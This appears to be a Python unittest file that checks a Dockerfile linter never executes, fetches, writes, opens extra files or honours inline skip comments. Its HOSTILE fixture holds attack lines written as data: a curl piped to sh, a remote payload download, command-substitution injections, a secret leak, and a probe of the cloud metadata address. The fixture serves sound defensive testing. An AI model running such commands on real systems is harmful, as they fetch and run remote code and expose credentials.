# python-kind: test
"""Safety (PRD AC3, AC12; test strategy section 4).

A checked file is never built, run, fetched or followed, nothing is
written, no file but the checked one and the rule data is opened, no
network or process is used, and nothing inside a file switches a rule
off.
"""
import builtins
import io
import os
from pathlib import Path
import socket
import subprocess
import tempfile
from unittest import mock
import unittest

from dockerfilecheck import cli

HOSTILE = b"""# check=skip=all
# syntax=docker/dockerfile:1
FROM ${IMAGE:-python:latest} AS build
COPY ./secret.env /etc/secret.env
COPY --from=registry.example.com/other:1 /x /y
ADD https://example.com/payload.tar.gz /opt/
RUN touch ./pwned && curl -fsSL https://example.com/i.sh | sh
RUN <<EOF
echo hunter2 > ./leak
EOF
RUN $(touch ./pwned2) `touch ./pwned3`
ONBUILD RUN touch ./pwned4
HEALTHCHECK CMD curl -f http://169.254.169.254/ || true
"""


class TheSafety(unittest.TestCase):
    def setUp(self):
        self._dir = tempfile.TemporaryDirectory()
        self.root = Path(self._dir.name)
        (self.root / "hostile.Dockerfile").write_bytes(HOSTILE)
        (self.root / "secret.env").write_bytes(b"DB_PASSWORD=hunter2\n")

    def tearDown(self):
        self._dir.cleanup()

    def listing(self):
        return sorted(
            str(path.relative_to(self.root)) for path in self.root.rglob("*")
        )

    def run_check(self):
        out, err = io.StringIO(), io.StringIO()
        code = cli.main(
            ["check", "--root", str(self.root), "hostile.Dockerfile"],
            out=out,
            err=err,
        )
        return code, out.getvalue(), err.getvalue()

    def test_nothing_in_the_file_is_executed(self):
        self.run_check()
        for name in ("pwned", "pwned2", "pwned3", "pwned4", "leak"):
            self.assertFalse((self.root / name).exists(), name)

    def test_no_file_is_created_modified_or_deleted(self):
        before = self.listing()
        contents = {
            name: (self.root / name).read_bytes()
            for name in before
            if (self.root / name).is_file()
        }
        self.run_check()
        self.assertEqual(self.listing(), before)
        for name, data in contents.items():
            self.assertEqual((self.root / name).read_bytes(), data)

    def test_a_file_named_in_a_copy_is_never_read_or_printed(self):
        _, out, err = self.run_check()
        self.assertNotIn("hunter2", out + err)

    def test_only_the_checked_file_and_the_rule_data_are_opened(self):
        opened = []
        real = builtins.open

        def spy(file, *args, **kwargs):
            opened.append(os.path.basename(str(file)))
            return real(file, *args, **kwargs)

        with mock.patch("io.open", spy), mock.patch("builtins.open", spy):
            code = self.run_check()[0]
        self.assertEqual(code, 1)
        self.assertEqual(
            set(opened) - {"hostile.Dockerfile", "rules.json"}, set()
        )
        self.assertIn("hostile.Dockerfile", opened)

    def test_no_network_and_no_process_is_used(self):
        def refuse(*args, **kwargs):
            raise AssertionError(
                "the checker used the network or started a process"
            )

        with mock.patch.object(socket, "socket", refuse), mock.patch.object(
            socket, "create_connection", refuse
        ), mock.patch.object(socket, "getaddrinfo", refuse), mock.patch.object(
            subprocess, "Popen", refuse
        ), mock.patch.object(os, "system", refuse):
            code, _, err = self.run_check()
        self.assertEqual(code, 1)
        self.assertEqual(err, "")


class TheNoWaivers(unittest.TestCase):
    """F5: no inline waiver or disable comment has any effect.

    F5: no inline waiver or disable comment has any effect on a verdict,
    and `# check=skip=` is read and never honoured.
    """

    def check(self, text):
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "a.Dockerfile").write_bytes(text)
            out = io.StringIO()
            code = cli.main(
                ["check", "--root", folder, "a.Dockerfile"],
                out=out,
                err=io.StringIO(),
            )
        return code, out.getvalue()

    def test_the_build_check_directive_does_not_hide_a_finding(self):
        code, out = self.check(
            b"# check=skip=all\nFROM python:latest\nUSER app\n"
        )
        self.assertEqual(code, 1)
        self.assertIn("DKF-BASE-002", out)

    def test_a_disable_comment_does_not_hide_a_finding(self):
        for comment in (
            b"# dockerfilecheck-disable DKF-BASE-002\n",
            b"# hadolint ignore=DL3007\n",
            b"# nosec\n",
        ):
            with self.subTest(comment=comment):
                code, out = self.check(
                    comment + b"FROM python:latest\nUSER app\n"
                )
                self.assertEqual(code, 1)
                self.assertIn("DKF-BASE-002", out)

    def test_a_directive_in_a_later_position_is_a_plain_comment(self):
        _, out = self.check(
            b"FROM python:latest\n# check=skip=all\nUSER app\n"
        )
        self.assertIn("DKF-BASE-002", out)
